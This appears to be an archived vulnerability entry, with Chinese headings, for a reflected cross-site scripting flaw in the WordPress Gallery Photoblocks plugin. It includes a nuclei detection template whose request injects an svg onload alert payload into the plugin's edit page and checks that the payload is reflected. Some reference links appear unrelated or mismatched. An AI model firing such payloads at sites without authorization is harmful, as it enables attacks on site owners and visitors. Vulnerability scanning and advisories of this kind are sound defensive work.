---
title: 'photoblocks-grid-gallery-xss: Gallery Photoblocks < 1.1.41 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wpchill
product: photoblocks grid gallery xss
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/photoblocks-grid-gallery-xss.yaml
biupoc_url: https://poc.biu.life/ti/hTyXgUKVKUYjYw4v5WRi5zG10cCZBeQcWK3tygcCoCOpfJb4I0Iq5X6mkieXEccUh5k62TeTsxTvno0ezcqfBaVCASwCHVxBJL3QpRJ-s-jXIn28HaHPfCFNA_I
references:
- https://patchstack.com/database/Wordpress/Plugin/photoblocks-grid-gallery/vulnerability/wordpress-gallery-photoblocks-plugin-1-3-2-cross-site-scripting-xss-vulnerability
- https://patchstack.com/database/wordpress/plugin/photoblocks-grid-gallery/vulnerability/wordpress-gallery-photoblocks-plugin-1-3-1-cross-site-scripting-xss-vulnerability
- https://seguridadwp.es/vulnerabilidades-wp/2026/01/cve-2026-24389-photoblocks-grid-xss-cd4e6063
- https://patchstack.com/database/Wordpress/Plugin/photoblocks-grid-gallery/vulnerability/wordpress-gallery-photoblocks-plugin-1-3-2-cross-site-scripting-xss-vulnerability?_s_id=cve
- https://www.scribd.com/document/750003702/nykaa
---

# photoblocks-grid-gallery-xss: Gallery Photoblocks < 1.1.41 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hTyXgUKVKUYjYw4v5WRi5zG10cCZBeQcWK3tygcCoCOpfJb4I0Iq5X6mkieXEccUh5k62TeTsxTvno0ezcqfBaVCASwCHVxBJL3QpRJ-s-jXIn28HaHPfCFNA_I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：photoblocks grid gallery xss
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Reflected Cross-Site Scripting (XSS) is a type of web vulnerability where an attacker injects malicious scripts into a website, and the injected code gets reflected back to the user's browser, executing the script in the context of the vulnerable website.

## PoC

```yaml
id: photoblocks-grid-gallery-xss

info:
  name: Gallery Photoblocks < 1.1.41 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    Reflected Cross-Site Scripting (XSS) is a type of web vulnerability where an attacker injects malicious scripts into a website, and the injected code gets reflected back to the user's browser, executing the script in the context of the vulnerable website.
  remediation: Fixed in version 1.1.41
  reference:
    - https://plugins.trac.wordpress.org/changeset/2117972
    - https://wpscan.com/vulnerability/5c57e78a-97b9-4e23-8935-e4c9d806c89d
    - https://wordpress.org/plugins/photoblocks-grid-gallery/
  classification:
    cpe: cpe:2.3:a:wpchill:gallery_photoblocks:*:*:*:*:wordpress:*:*:*
    cwe-id: CWE-79,CWE-83
  metadata:
    verified: true
    max-request: 1
    vendor: wpchill
    product: gallery_photoblocks
    publicwww-query: "/wp-content/plugins/photoblocks-grid-gallery/"
  tags: wordpress,wpscan,photoblocks,wp-plugin,wp,xss,vuln

http:
  - raw:
      - |
        GET /wp-content/plugins/photoblocks-grid-gallery/admin/partials/photoblocks-edit.php?id=%22%3E%3Csvg/onload=alert(document.domain)%3E HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "<svg/onload=alert(document.domain)>")'
          - 'contains(body, "PhotoBlocks")'
        condition: and
# digest: 4a0a0047304502201036e7c3475bc2f99e5e8da76990c5c3c242d9289ada203aa579f66f471c122a022100c946ed9e11e764750b430dffc93a5f936236c5ef5592b9e3c7d6e0232a3321a6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_photoblocks-grid-gallery-xss-gallery-photoblocks-1-1-41-cross-site-scripting.yaml`](../../pocs/2025/2025_photoblocks-grid-gallery-xss-gallery-photoblocks-1-1-41-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/photoblocks-grid-gallery-xss.yaml
- https://patchstack.com/database/Wordpress/Plugin/photoblocks-grid-gallery/vulnerability/wordpress-gallery-photoblocks-plugin-1-3-2-cross-site-scripting-xss-vulnerability
- https://patchstack.com/database/wordpress/plugin/photoblocks-grid-gallery/vulnerability/wordpress-gallery-photoblocks-plugin-1-3-1-cross-site-scripting-xss-vulnerability
- https://seguridadwp.es/vulnerabilidades-wp/2026/01/cve-2026-24389-photoblocks-grid-xss-cd4e6063
- https://patchstack.com/database/Wordpress/Plugin/photoblocks-grid-gallery/vulnerability/wordpress-gallery-photoblocks-plugin-1-3-2-cross-site-scripting-xss-vulnerability?_s_id=cve
- https://www.scribd.com/document/750003702/nykaa
